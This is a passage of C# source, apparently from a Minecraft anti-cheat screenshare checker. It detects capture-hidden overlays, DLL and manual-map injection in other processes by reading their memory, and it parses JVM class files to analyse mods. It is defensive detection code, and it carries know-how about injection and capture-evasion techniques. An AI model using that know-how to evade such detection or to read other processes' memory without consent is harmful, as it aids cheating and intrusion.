                        if (wPid <= 4 || wPid == selfPid) return true;

                        StringBuilder sb = new StringBuilder(256);
                        int len = GetWindowText(hWnd, sb, 256);
                        bool vis = IsWindowVisible(hWnd);

                        if (vis && len > 0) guiPids.Add(wPid);

                        // StreamBypass / Anti-Screenshare Overlay Detector: check WDA_EXCLUDEFROMCAPTURE (0x11) on Minecraft or click-through topmost overlays!
                        if (vis)
                        {
                            uint aff = 0;
                            if (GetWindowDisplayAffinity(hWnd, out aff) && (aff == WDA_EXCLUDEFROMCAPTURE || aff == WDA_MONITOR))
                            {
                                string pNameAff = "";
                                try { pNameAff = Process.GetProcessById(wPid).ProcessName.ToLowerInvariant(); } catch { }
                                int exStyle = GetWindowLong32(hWnd, GWL_EXSTYLE);
                                bool isClickThroughOverlay = ((exStyle & WS_EX_TOPMOST) != 0) && (((exStyle & WS_EX_LAYERED) != 0) || ((exStyle & WS_EX_TRANSPARENT) != 0));
                                bool isMcWin = (pNameAff == "javaw" || pNameAff == "java");
                                bool isBenignProtected = (pNameAff == "chrome" || pNameAff == "msedge" || pNameAff == "firefox" || pNameAff == "opera" ||
                                                          pNameAff == "brave" || pNameAff == "browser" || pNameAff == "vivaldi" || pNameAff == "explorer" ||
                                                          pNameAff == "applicationframehost" || pNameAff == "lockapp" || pNameAff == "searchhost" ||
                                                          pNameAff == "shellexperiencehost" || pNameAff == "textinputhost" || pNameAff == "discord" ||
                                                          pNameAff == "telegram" || pNameAff == "ayugram" || pNameAff == "obs64" || pNameAff == "nvidia overlay" ||
                                                          pNameAff == "nvidia share" || pNameAff == "snippingtool" || pNameAff == "screenclippinghost");
                                if ((isMcWin || (isClickThroughOverlay && !isBenignProtected)) && seenTitles.Add("wda|" + wPid))
                                {
                                    ForensicAlert a = new ForensicAlert();
                                    a.Source = "dualmc";
                                    a.Severity = "high";
                                    a.Title = string.Format("[StreamBypass / Анти-демка] Окно {0}.exe скрыто от захвата экрана!", string.IsNullOrEmpty(pNameAff) ? ("PID " + wPid) : pNameAff);
                                    a.Detail = string.Format("Установлен Win32 флаг DisplayAffinity=0x{0:X} (WDA_EXCLUDEFROMCAPTURE) — окно/оверлей невидимо на демке экрана (Discord/OBS/AnyDesk)!", aff);
                                    a.Path = string.Format("{0}.exe (PID {1}, hWnd 0x{2:X})", pNameAff, wPid, hWnd.ToInt64());
                                    a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                    outAlerts.Add(a);
                                }
                            }
                        }

                        if (len < 4) return true;

                        string title = sb.ToString().Trim();
                        string low = title.ToLowerInvariant();
                        if (low.Contains("enjoy.bat") || low.Contains("antigravity")) return true;

                        for (int i = 0; i < winSigs.Length; i++)
                        {
                            if (low.Contains(winSigs[i][0]) && seenTitles.Add(wPid + "|" + winSigs[i][0]))
                            {
                                string pName = "PID " + wPid;
                                try { pName = Process.GetProcessById(wPid).ProcessName + ".exe"; } catch { }
                                if (IsIgnoredHostProcess(pName) && winSigs[i][0] != "idle shell 3.") continue;
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "window";
                                a.Severity = winSigs[i][2];
                                a.Title = "[Окно] " + winSigs[i][1];
                                a.Detail = string.Format("Заголовок окна: «{0}» (процесс {1}, PID {2})", title, pName, wPid);
                                a.Path = string.Format("{0} (PID {1})", pName, wPid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                outAlerts.Add(a);
                            }
                        }
                    }
                    catch { }
                    return true;
                }, IntPtr.Zero);
            }
            catch { }
            return new List<int>(guiPids);
        }

        private const uint PAGE_EXECUTE = 0x10;
        private const uint PAGE_EXECUTE_READ = 0x20;

        // Ultra-fast zero-allocation Aho-Corasick + Executable Manual-Map PE scanner for third-party GUI host processes ("Inject into another process": AyuGram, Telegram, Discord, AmneziaVPN, Chrome, CapCut, NVIDIA Overlay, explorer, conhost!)
        public static void ScanInjectedHostProcess(int pid, string procName, bool checkNativeManualMap, List<ForensicAlert> outAlerts, List<TimelineEvent> timeline)
        {
            if (pid <= 4 || pid == Process.GetCurrentProcess().Id) return;
            if (IsIgnoredHostProcess(procName) && !string.Equals(procName, "conhost.exe", StringComparison.OrdinalIgnoreCase)) return;

            IntPtr hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, false, pid);
            if (hProc == IntPtr.Zero) return;

            Stopwatch sw = Stopwatch.StartNew();
            try
            {
                // 1. Quick check for suspicious DLLs injected into host process from outside its own folder (Downloads/Desktop/Recycle Bin)
                try
                {
                    Process p = Process.GetProcessById(pid);
                    string winDir = Environment.GetFolderPath(Environment.SpecialFolder.Windows).ToLowerInvariant();
                    string hostDir = "";
                    try { hostDir = (Path.GetDirectoryName(p.MainModule.FileName) ?? "").ToLowerInvariant(); } catch { }
                    foreach (ProcessModule mod in p.Modules)
                    {
                        string mp = mod.FileName ?? "";
                        string low = mp.ToLowerInvariant();
                        if (!low.EndsWith(".dll")) continue;
                        string fn = Path.GetFileName(low);
                        string modDir = "";
                        try { modDir = (Path.GetDirectoryName(low) ?? ""); } catch { }
                        if (!string.IsNullOrEmpty(hostDir) && (modDir == hostDir || modDir.StartsWith(hostDir + "\\"))) continue;
                        if (!low.StartsWith(winDir) && (low.Contains("\\downloads\\") || low.Contains("\\desktop\\") || low.Contains("\\$recycle.bin\\")))
                        {
                            ForensicAlert a = new ForensicAlert();
                            a.Source = "hostinject";
                            a.Severity = "high";
                            a.Title = string.Format("[Инжект DLL в {0}] Загружена чужая DLL из подозрительной папки!", procName);
                            a.Detail = "В процесс подгружена сторонняя DLL из Downloads/Desktop/Корзины (вне папки программы): " + mp;
                            a.Path = string.Format("{0} (PID {1}) -> {2}", procName, pid, fn);
                            a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                            outAlerts.Add(a);
                            break;
                        }
                    }
                }
                catch { }

                // 2. Fast streaming MEM_PRIVATE RAM scan via HostAc (or strict BrowserHostAc for browsers so open tabs/history never false-positive!)
                AhoCorasick ac = IsBrowserProcess(procName) ? BrowserHostAc : HostAc;
                Dictionary<string, RamMatch> hits = new Dictionary<string, RamMatch>(StringComparer.Ordinal);
                ulong addr = 0x10000;
                ulong maxAddr = IntPtr.Size == 8 ? 0x00007FFFFFFF0000UL : 0x7FFF0000UL;
                const int CHUNK_SIZE = 2 * 1024 * 1024;
                const ulong MAX_BYTES = 120UL * 1024UL * 1024UL;
                const int MAX_MS = 750;
                byte[] buf = new byte[CHUNK_SIZE];
                ulong totalRead = 0;
                int unbackedExecPe = 0;
                string firstPeDetail = "";

                MEMORY_BASIC_INFORMATION mbi;
                uint mbiSize = (uint)Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION));

                while (addr < maxAddr && totalRead < MAX_BYTES && sw.ElapsedMilliseconds < MAX_MS)
                {
                    IntPtr qRes = VirtualQueryEx(hProc, (IntPtr)addr, out mbi, mbiSize);
                    if (qRes == IntPtr.Zero) break;

                    ulong regionBase = (ulong)mbi.BaseAddress.ToInt64();
                    ulong regionSize = (ulong)mbi.RegionSize.ToInt64();
                    if (regionSize == 0) break;
                    ulong nextAddr = regionBase + regionSize;
                    if (nextAddr <= addr) break;
                    addr = nextAddr;

                    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_PRIVATE) continue;
                    if ((mbi.Protect & PAGE_NOACCESS) != 0 || (mbi.Protect & PAGE_GUARD) != 0) continue;

                    bool isExec = (mbi.Protect & (PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY)) != 0;
                    string tag = isExec ? "HOST-EXEC" : "HOST-PRIV";

                    ulong offset = 0;
                    bool checkedPe = false;
                    while (offset < regionSize && totalRead < MAX_BYTES && sw.ElapsedMilliseconds < MAX_MS)
                    {
                        int toRead = (int)Math.Min((ulong)CHUNK_SIZE, regionSize - offset);
                        IntPtr bytesReadPtr;
                        if (!ReadProcessMemory(hProc, (IntPtr)(regionBase + offset), buf, (IntPtr)toRead, out bytesReadPtr)) break;
                        int n = bytesReadPtr.ToInt32();
                        if (n <= 0) break;
                        totalRead += (ulong)n;
                        offset += (ulong)toRead;

                        // Check Executable MEM_PRIVATE for unbacked Manual-Mapped PE/DLL (MZ + PE\0\0) in non-JIT native GUI hosts!
                        if (!checkedPe && checkNativeManualMap && isExec && regionSize >= 32768 && n >= 256)
                        {
                            checkedPe = true;
                            if (buf[0] == 0x4D && buf[1] == 0x5A)
                            {
                                int peOff = BitConverter.ToInt32(buf, 0x3C);
                                if (peOff > 0x40 && peOff + 4 < n &&
                                    buf[peOff] == 0x50 && buf[peOff + 1] == 0x45 &&
                                    buf[peOff + 2] == 0x00 && buf[peOff + 3] == 0x00)
                                {
                                    unbackedExecPe++;
                                    if (string.IsNullOrEmpty(firstPeDetail))
                                        firstPeDetail = string.Format("Исполняемый PE/DLL заголовок в MEM_PRIVATE @ 0x{0:X} ({1} КБ) внутри {2} (PID {3}) — Manual-Map инжект в чужой процесс!", regionBase, regionSize / 1024, procName, pid);
                                }
                            }
                        }

                        if (!IsMostlyZeroSample(buf, n))
                        {
                            ac.ScanAsciiBuffer(buf, n, regionBase + offset - (ulong)n, tag, hits);
                            ac.ScanUtf16LeBuffer(buf, n, regionBase + offset - (ulong)n, tag, hits);
                        }
                    }
                }

                if (unbackedExecPe > 0)
                {
                    ForensicAlert a = new ForensicAlert();
                    a.Source = "hostinject";
                    a.Severity = "high";
                    a.Title = string.Format("[Manual-Map в {0}] Исполняемый PE/DLL в приватной памяти (×{1})!", procName, unbackedExecPe);
                    a.Detail = firstPeDetail;
                    a.Path = string.Format("{0} (PID {1})", procName, pid);
                    a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                    outAlerts.Add(a);
                }

                foreach (RamMatch rm in hits.Values)
                {
                    // Skip any snippet belonging to enjoy.bat / dev transcript
                    bool isSelf = false;
                    string snip = rm.Samples.Count > 0 ? rm.Samples[0] : rm.Pattern;
                    string sLow = snip.ToLowerInvariant();
                    if (sLow.Contains("enjoy.bat") || sLow.Contains("mcsschecker") || sLow.Contains("antigravity") || sLow.Contains("transcript") || sLow.Contains("hadd("))
                        isSelf = true;
                    if (isSelf) continue;

                    ForensicAlert a = new ForensicAlert();
                    a.Source = "hostinject";
                    a.Severity = "high";
                    a.Title = string.Format("[Инжект в {0}] {1}", procName, rm.Label);
                    a.Detail = string.Format("Найдено в памяти чужого процесса {0} (PID {1}, совпадений: {2}): {3}", procName, pid, rm.HitCount, snip);
                    a.Path = string.Format("{0} (PID {1})", procName, pid);
                    a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                    outAlerts.Add(a);
                    if (timeline != null)
                    {
                        TimelineEvent te = new TimelineEvent();
                        te.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                        te.Source = "HostRAM"; te.Action = "Инжект в " + procName + ": " + rm.Label; te.Target = procName + " (PID " + pid + ")"; te.Severity = "high";
                        timeline.Add(te);
                    }
                }
            }
            catch { }
            finally { CloseHandle(hProc); }
        }
    }

    // ========================================================================
    // JVM Constant Pool & Class Binary Structures + Static Mod Analyzer
    // ========================================================================
    public class MemberRef
    {
        public string Owner;
        public string Name;
        public string Descriptor;
    }

    public class FieldWriteOp
    {
        public MemberRef Field;
        public string ConstHint;
    }

    public class AnnotationInfo
    {
        public string TypeDesc;
        public Dictionary<string, List<string>> Values;
        public List<AnnotationInfo> Nested;
        public AnnotationInfo()
        {
            Values = new Dictionary<string, List<string>>(StringComparer.Ordinal);
            Nested = new List<AnnotationInfo>();
        }
        public void AddValue(string key, string val)
        {
            List<string> list;
            if (!Values.TryGetValue(key, out list)) { list = new List<string>(); Values[key] = list; }
            list.Add(val);
        }
    }

    public class MethodInfo
    {
        public int AccessFlags;
        public string Name;
        public string Descriptor;
        public List<AnnotationInfo> Annotations;
        public List<MemberRef> FieldReads;
        public List<FieldWriteOp> FieldWrites;
        public List<MemberRef> MethodCalls;
        public List<string> NewClasses;
        public List<string> StringLiterals;
        public List<double> NumericConstants;
        public List<int> IntConstants;
        public int InvokeDynamicOps;
        public MethodInfo()
        {
            Annotations = new List<AnnotationInfo>();
            FieldReads = new List<MemberRef>();
            FieldWrites = new List<FieldWriteOp>();
            MethodCalls = new List<MemberRef>();
            NewClasses = new List<string>();
            StringLiterals = new List<string>();
            NumericConstants = new List<double>();
            IntConstants = new List<int>();
        }
    }

    public class FieldInfo
    {
        public int AccessFlags;
        public string Name;
        public string Descriptor;
        public List<AnnotationInfo> Annotations;
        public FieldInfo() { Annotations = new List<AnnotationInfo>(); }
    }

    public class ParsedClass
    {
        public string EntryPath;
        public string ThisClass;
        public string SuperClass;
        public List<string> Interfaces;
        public int AccessFlags;
        public int MajorVersion;
        public string SourceFile;
        public bool HasSourceFile;
        public bool IsMixin;
        public List<string> MixinTargetClasses;
        public List<AnnotationInfo> ClassAnnotations;
        public List<FieldInfo> Fields;
        public List<MethodInfo> Methods;
        public HashSet<string> ReferencedClasses;
        public List<MemberRef> AllMethodRefs;
        public List<MemberRef> AllFieldRefs;
        public List<string> AllStrings;
        public List<double> AllNumbers;
        public int InvokeDynamicPoolCount;
        public int CustomBootstrapCount;
        public List<string> CustomBootstrapOwners;
        public bool ParseFailed;
        public string ParseError;
        public ParsedClass()
        {
            Interfaces = new List<string>();
            MixinTargetClasses = new List<string>();
            ClassAnnotations = new List<AnnotationInfo>();
            Fields = new List<FieldInfo>();
            Methods = new List<MethodInfo>();
            ReferencedClasses = new HashSet<string>(StringComparer.Ordinal);
            AllMethodRefs = new List<MemberRef>();
            AllFieldRefs = new List<MemberRef>();
            AllStrings = new List<string>();
            AllNumbers = new List<double>();
            CustomBootstrapOwners = new List<string>();
        }
    }

    internal class ByteReader
    {
        private readonly byte[] _data;
        public int Pos;
        public int Length { get { return _data.Length; } }
        public ByteReader(byte[] data) { _data = data; Pos = 0; }
        public byte ReadU1() { if (Pos >= _data.Length) throw new EndOfStreamException("EOF u1"); return _data[Pos++]; }
        public sbyte ReadS1() { return (sbyte)ReadU1(); }
        public ushort ReadU2() { if (Pos + 2 > _data.Length) throw new EndOfStreamException("EOF u2"); return (ushort)((_data[Pos++] << 8) | _data[Pos++]); }
        public short ReadS2() { return (short)ReadU2(); }
        public uint ReadU4() { if (Pos + 4 > _data.Length) throw new EndOfStreamException("EOF u4"); return ((uint)_data[Pos++] << 24) | ((uint)_data[Pos++] << 16) | ((uint)_data[Pos++] << 8) | _data[Pos++]; }
        public int ReadS4() { return (int)ReadU4(); }
        public long ReadS8() { ulong hi = ReadU4(); ulong lo = ReadU4(); return (long)((hi << 32) | lo); }
        public float ReadFloat() { if (Pos + 4 > _data.Length) throw new EndOfStreamException("EOF f"); byte[] b = new byte[4]; b[3] = _data[Pos++]; b[2] = _data[Pos++]; b[1] = _data[Pos++]; b[0] = _data[Pos++]; return BitConverter.ToSingle(b, 0); }
        public double ReadDouble() { if (Pos + 8 > _data.Length) throw new EndOfStreamException("EOF d"); byte[] b = new byte[8]; for (int i = 7; i >= 0; i--) b[i] = _data[Pos++]; return BitConverter.ToDouble(b, 0); }
        public byte[] ReadBytes(int count) { if (count < 0 || Pos + count > _data.Length) throw new EndOfStreamException("EOF bytes"); byte[] r = new byte[count]; Buffer.BlockCopy(_data, Pos, r, 0, count); Pos += count; return r; }
        public void Skip(int count) { if (count < 0 || Pos + count > _data.Length) throw new EndOfStreamException("EOF skip"); Pos += count; }
        public string ReadModifiedUtf8(int len) { byte[] b = ReadBytes(len); try { return Encoding.UTF8.GetString(b); } catch { return Encoding.GetEncoding("ISO-8859-1").GetString(b); } }
    }

    internal class CpEntry
    {
        public byte Tag; public string StrVal; public int IntVal; public float FloatVal; public long LongVal; public double DoubleVal; public int Index1; public int Index2;
    }

    public static class JvmClassParser
    {
        private static readonly HashSet<string> StandardBootstraps = new HashSet<string>(StringComparer.Ordinal)
        {
            "java/lang/invoke/LambdaMetafactory", "java/lang/invoke/StringConcatFactory",
            "java/lang/runtime/ObjectMethods", "java/lang/runtime/SwitchBootstraps",
            "java/lang/invoke/ConstantBootstraps", "scala/runtime/LambdaDeserialize"
        };

        public static ParsedClass Parse(byte[] bytes, string entryPath)
        {
            ParsedClass pc = new ParsedClass();
            pc.EntryPath = entryPath;
            try
            {
                if (bytes == null || bytes.Length < 10) { pc.ParseFailed = true; pc.ParseError = "Файл слишком мал для JVM .class"; return pc; }
                ByteReader r = new ByteReader(bytes);
                uint magic = r.ReadU4();
                if (magic != 0xCAFEBABE) { pc.ParseFailed = true; pc.ParseError = string.Format("Неверная сигнатура: 0x{0:X8}", magic); return pc; }
                r.ReadU2(); // minor
                ushort major = r.ReadU2();
                pc.MajorVersion = major;
                if (major < 45 || major > 80) { pc.ParseFailed = true; pc.ParseError = "Нестандартная версия байткода: " + major; return pc; }
                int cpCount = r.ReadU2();
                if (cpCount < 1 || cpCount > 65535) { pc.ParseFailed = true; pc.ParseError = "Некорректный Constant Pool"; return pc; }

                CpEntry[] cp = new CpEntry[cpCount];
                for (int i = 1; i < cpCount; i++)
                {
                    byte tag = r.ReadU1();
                    CpEntry e = new CpEntry(); e.Tag = tag;
                    switch (tag)
                    {
                        case 1: e.StrVal = r.ReadModifiedUtf8(r.ReadU2()); break;
                        case 3: e.IntVal = r.ReadS4(); break;
                        case 4: e.FloatVal = r.ReadFloat(); break;
                        case 5: e.LongVal = r.ReadS8(); cp[i] = e; i++; continue;
                        case 6: e.DoubleVal = r.ReadDouble(); cp[i] = e; i++; continue;
                        case 7: case 8: case 16: case 19: case 20: e.Index1 = r.ReadU2(); break;
                        case 9: case 10: case 11: case 12: case 17: case 18:
                            e.Index1 = r.ReadU2(); e.Index2 = r.ReadU2();
                            if (tag == 18) pc.InvokeDynamicPoolCount++;
                            break;
                        case 15: e.IntVal = r.ReadU1(); e.Index1 = r.ReadU2(); break;
                        default: pc.ParseFailed = true; pc.ParseError = "Неизвестный тег CP: " + tag; return pc;
                    }
                    cp[i] = e;
                }

                for (int i = 1; i < cpCount; i++)
                {
                    CpEntry e = cp[i];
                    if (e == null) continue;
                    if (e.Tag == 7) { string cn = GetUtf8(cp, e.Index1); if (!string.IsNullOrEmpty(cn)) pc.ReferencedClasses.Add(cn); }
                    else if (e.Tag == 8) { string sv = GetUtf8(cp, e.Index1); if (sv != null) pc.AllStrings.Add(sv); }
                    else if (e.Tag == 4) pc.AllNumbers.Add(e.FloatVal);
                    else if (e.Tag == 6) pc.AllNumbers.Add(e.DoubleVal);
                    else if (e.Tag == 9) { MemberRef mr = ResolveMemberRef(cp, i); if (mr != null) pc.AllFieldRefs.Add(mr); }
                    else if (e.Tag == 10 || e.Tag == 11) { MemberRef mr = ResolveMemberRef(cp, i); if (mr != null) pc.AllMethodRefs.Add(mr); }
                }

                pc.AccessFlags = r.ReadU2();
                pc.ThisClass = GetClassName(cp, r.ReadU2()) ?? entryPath;
                pc.SuperClass = GetClassName(cp, r.ReadU2()) ?? "";
                int ifaceCount = r.ReadU2();
                for (int i = 0; i < ifaceCount; i++) { string n = GetClassName(cp, r.ReadU2()); if (!string.IsNullOrEmpty(n)) pc.Interfaces.Add(n); }

                int fieldsCount = r.ReadU2();
                for (int i = 0; i < fieldsCount; i++)
                {
                    FieldInfo fi = new FieldInfo();
                    fi.AccessFlags = r.ReadU2();
                    fi.Name = GetUtf8(cp, r.ReadU2()) ?? "";
                    fi.Descriptor = GetUtf8(cp, r.ReadU2()) ?? "";
                    int ac = r.ReadU2();
                    for (int a = 0; a < ac; a++)
                    {
                        string an = GetUtf8(cp, r.ReadU2()) ?? "";
                        int al = (int)r.ReadU4(); int ep = r.Pos + al;
                        if (an == "RuntimeVisibleAnnotations" || an == "RuntimeInvisibleAnnotations") ParseAnnotations(r, cp, fi.Annotations, ep);
                        if (ep <= r.Length) r.Pos = ep; else throw new InvalidDataException("Field attr overflow");
                    }
                    pc.Fields.Add(fi);
                }

                int methodsCount = r.ReadU2();
                for (int i = 0; i < methodsCount; i++)
                {
                    MethodInfo mi = new MethodInfo();
                    mi.AccessFlags = r.ReadU2();
                    mi.Name = GetUtf8(cp, r.ReadU2()) ?? "";
                    mi.Descriptor = GetUtf8(cp, r.ReadU2()) ?? "";
                    int ac = r.ReadU2();
                    for (int a = 0; a < ac; a++)
                    {
                        string an = GetUtf8(cp, r.ReadU2()) ?? "";
                        int al = (int)r.ReadU4(); int ep = r.Pos + al;
                        if (an == "RuntimeVisibleAnnotations" || an == "RuntimeInvisibleAnnotations") ParseAnnotations(r, cp, mi.Annotations, ep);
                        else if (an == "Code") ParseCodeAttribute(r, cp, mi, ep);
                        if (ep <= r.Length) r.Pos = ep; else throw new InvalidDataException("Method attr overflow");
                    }
                    pc.Methods.Add(mi);
                }

                int classAc = r.ReadU2();
                for (int a = 0; a < classAc; a++)
                {
                    string an = GetUtf8(cp, r.ReadU2()) ?? "";
                    int al = (int)r.ReadU4(); int ep = r.Pos + al;
                    if (an == "RuntimeVisibleAnnotations" || an == "RuntimeInvisibleAnnotations") ParseAnnotations(r, cp, pc.ClassAnnotations, ep);
                    else if (an == "SourceFile" && al == 2) { pc.HasSourceFile = true; pc.SourceFile = GetUtf8(cp, r.ReadU2()) ?? ""; }
                    else if (an == "BootstrapMethods") ParseBootstrapMethods(r, cp, pc, ep);
                    if (ep <= r.Length) r.Pos = ep; else throw new InvalidDataException("Class attr overflow");
                }

                foreach (AnnotationInfo ann in pc.ClassAnnotations)
                {
                    if (ann.TypeDesc == "Lorg/spongepowered/asm/mixin/Mixin;")
                    {
                        pc.IsMixin = true;
                        List<string> vals;
                        if (ann.Values.TryGetValue("value", out vals))
                            foreach (string v in vals) { string nm = NormalizeClassDesc(v); if (!string.IsNullOrEmpty(nm)) pc.MixinTargetClasses.Add(nm); }
                        if (ann.Values.TryGetValue("targets", out vals))
                            foreach (string t in vals) { string nm = NormalizeClassDesc(t); if (!string.IsNullOrEmpty(nm)) pc.MixinTargetClasses.Add(nm); }
                    }
                }
            }
            catch (Exception ex) { pc.ParseFailed = true; pc.ParseError = ex.Message; }
            return pc;
        }

        private static string NormalizeClassDesc(string raw)
        {
            if (string.IsNullOrEmpty(raw)) return "";
            string s = raw.Trim();
            if (s.StartsWith("L") && s.EndsWith(";")) s = s.Substring(1, s.Length - 2);
            return s.Replace('.', '/');
        }
        private static string GetUtf8(CpEntry[] cp, int idx) { return (idx > 0 && idx < cp.Length && cp[idx] != null && cp[idx].Tag == 1) ? cp[idx].StrVal : null; }
        private static string GetClassName(CpEntry[] cp, int idx) { return (idx > 0 && idx < cp.Length && cp[idx] != null && cp[idx].Tag == 7) ? GetUtf8(cp, cp[idx].Index1) : null; }
        private static MemberRef ResolveMemberRef(CpEntry[] cp, int idx)
        {
            if (idx <= 0 || idx >= cp.Length) return null;
            CpEntry e = cp[idx];
            if (e == null || (e.Tag != 9 && e.Tag != 10 && e.Tag != 11)) return null;
            string owner = GetClassName(cp, e.Index1);
            if (e.Index2 <= 0 || e.Index2 >= cp.Length) return null;
            CpEntry nat = cp[e.Index2];
            if (nat == null || nat.Tag != 12) return null;
            string name = GetUtf8(cp, nat.Index1), desc = GetUtf8(cp, nat.Index2);
            if (owner == null || name == null || desc == null) return null;
            MemberRef mr = new MemberRef(); mr.Owner = owner; mr.Name = name; mr.Descriptor = desc; return mr;
        }

        private static void ParseBootstrapMethods(ByteReader r, CpEntry[] cp, ParsedClass pc, int endPos)
        {
            if (r.Pos + 2 > endPos) return;
            int num = r.ReadU2();
            for (int i = 0; i < num && r.Pos + 4 <= endPos; i++)
            {
                int mhIdx = r.ReadU2(); int numArgs = r.ReadU2();
                for (int j = 0; j < numArgs && r.Pos + 2 <= endPos; j++) r.ReadU2();
                if (mhIdx > 0 && mhIdx < cp.Length && cp[mhIdx] != null && cp[mhIdx].Tag == 15)
                {
                    MemberRef mr = ResolveMemberRef(cp, cp[mhIdx].Index1);
                    if (mr != null && !StandardBootstraps.Contains(mr.Owner) && !mr.Owner.StartsWith("java/"))
                    {
                        pc.CustomBootstrapCount++;
                        if (!pc.CustomBootstrapOwners.Contains(mr.Owner)) pc.CustomBootstrapOwners.Add(mr.Owner);
                    }
                }
            }
        }

        private static void ParseAnnotations(ByteReader r, CpEntry[] cp, List<AnnotationInfo> target, int endPos)
        {
            if (r.Pos + 2 > endPos) return;
            int count = r.ReadU2();
            for (int i = 0; i < count && r.Pos < endPos; i++)
            {
                AnnotationInfo ann = ReadAnnotation(r, cp, endPos);
                if (ann != null) target.Add(ann);
            }
        }

        private static AnnotationInfo ReadAnnotation(ByteReader r, CpEntry[] cp, int endPos)
        {
            if (r.Pos + 4 > endPos) return null;
            AnnotationInfo ann = new AnnotationInfo();
            ann.TypeDesc = GetUtf8(cp, r.ReadU2()) ?? "";
            int np = r.ReadU2();
            for (int p = 0; p < np && r.Pos + 2 <= endPos; p++)
            {
                string en = GetUtf8(cp, r.ReadU2()) ?? "";
                ReadElementValue(r, cp, ann, en, endPos);
            }
            return ann;
        }

        private static void ReadElementValue(ByteReader r, CpEntry[] cp, AnnotationInfo parent, string key, int endPos)
        {
            if (r.Pos >= endPos) return;
            char tag = (char)r.ReadU1();
            switch (tag)
            {
                case 'B': case 'C': case 'D': case 'F': case 'I': case 'J': case 'S': case 'Z': case 's':
                    {
                        int idx = r.ReadU2();
                        CpEntry e = (idx > 0 && idx < cp.Length) ? cp[idx] : null;
                        if (e != null)
                        {
                            if (tag == 's' && e.Tag == 1) parent.AddValue(key, e.StrVal ?? "");
                            else if (tag == 'Z' && e.Tag == 3) parent.AddValue(key, e.IntVal != 0 ? "true" : "false");
                            else if (e.Tag == 3) parent.AddValue(key, e.IntVal.ToString(CultureInfo.InvariantCulture));
                            else if (e.Tag == 4) parent.AddValue(key, e.FloatVal.ToString(CultureInfo.InvariantCulture));
                            else if (e.Tag == 6) parent.AddValue(key, e.DoubleVal.ToString(CultureInfo.InvariantCulture));
                        }
                    }
                    break;
                case 'e': parent.AddValue(key, (GetUtf8(cp, r.ReadU2()) ?? "") + "." + (GetUtf8(cp, r.ReadU2()) ?? "")); break;
                case 'c': parent.AddValue(key, GetUtf8(cp, r.ReadU2()) ?? ""); break;
                case '@': { AnnotationInfo n = ReadAnnotation(r, cp, endPos); if (n != null) { parent.Nested.Add(n); parent.AddValue(key, n.TypeDesc); } } break;
                case '[': { int al = r.ReadU2(); for (int k = 0; k < al && r.Pos < endPos; k++) ReadElementValue(r, cp, parent, key, endPos); } break;
                default: r.Pos = endPos; break;
            }
        }

        private static void ParseCodeAttribute(ByteReader r, CpEntry[] cp, MethodInfo mi, int endPos)
        {
            if (r.Pos + 8 > endPos) return;
            r.ReadU2(); r.ReadU2();
            int codeLen = (int)r.ReadU4();
            if (codeLen < 0 || r.Pos + codeLen > endPos) return;
            int codeStart = r.Pos, codeEnd = codeStart + codeLen;
            string lastConst = null; int constAge = 99;

            while (r.Pos < codeEnd)
            {
                int pcOff = r.Pos - codeStart;
                byte op = r.ReadU1();
                constAge++;
                if (constAge > 3) lastConst = null;
                switch (op)
                {
                    case 0x02: lastConst = "-1"; constAge = 0; mi.IntConstants.Add(-1); break;
                    case 0x03: lastConst = "0"; constAge = 0; mi.IntConstants.Add(0); break;
                    case 0x04: lastConst = "1"; constAge = 0; mi.IntConstants.Add(1); break;
                    case 0x05: lastConst = "2"; constAge = 0; mi.IntConstants.Add(2); break;
                    case 0x06: lastConst = "3"; constAge = 0; mi.IntConstants.Add(3); break;
                    case 0x07: lastConst = "4"; constAge = 0; mi.IntConstants.Add(4); break;
                    case 0x08: lastConst = "5"; constAge = 0; mi.IntConstants.Add(5); break;
                    case 0x0B: case 0x0E: lastConst = "0.0"; constAge = 0; mi.NumericConstants.Add(0.0); break;
                    case 0x0C: case 0x0F: lastConst = "1.0"; constAge = 0; mi.NumericConstants.Add(1.0); break;
                    case 0x0D: lastConst = "2.0"; constAge = 0; mi.NumericConstants.Add(2.0); break;
                    case 0x10: { int v = r.ReadS1(); lastConst = v.ToString(CultureInfo.InvariantCulture); constAge = 0; mi.IntConstants.Add(v); } break;
                    case 0x11: { int v = r.ReadS2(); lastConst = v.ToString(CultureInfo.InvariantCulture); constAge = 0; mi.IntConstants.Add(v); } break;
                    case 0x12: { lastConst = HandleLdc(cp, r.ReadU1(), mi); if (lastConst != null) constAge = 0; } break;
                    case 0x13: case 0x14: { lastConst = HandleLdc(cp, r.ReadU2(), mi); if (lastConst != null) constAge = 0; } break;
                    case 0x15: case 0x16: case 0x17: case 0x18: case 0x19:
                    case 0x36: case 0x37: case 0x38: case 0x39: case 0x3A:
                    case 0xA9: case 0xBC: r.Skip(1); break;
                    case 0x84: case 0x99: case 0x9A: case 0x9B: case 0x9C: case 0x9D: case 0x9E:
                    case 0x9F: case 0xA0: case 0xA1: case 0xA2: case 0xA3: case 0xA4: case 0xA5:
                    case 0xA6: case 0xA7: case 0xA8: case 0xBD: case 0xC0: case 0xC1: case 0xC6: case 0xC7: r.Skip(2); break;
                    case 0xB2: case 0xB4: { MemberRef mr = ResolveMemberRef(cp, r.ReadU2()); if (mr != null) mi.FieldReads.Add(mr); } break;
                    case 0xB3: case 0xB5:
                        {
                            MemberRef mr = ResolveMemberRef(cp, r.ReadU2());
                            if (mr != null) { FieldWriteOp fw = new FieldWriteOp(); fw.Field = mr; fw.ConstHint = lastConst; mi.FieldWrites.Add(fw); }
                            lastConst = null;
                        }
                        break;
                    case 0xB6: case 0xB7: case 0xB8: { MemberRef mr = ResolveMemberRef(cp, r.ReadU2()); if (mr != null) mi.MethodCalls.Add(mr); } break;
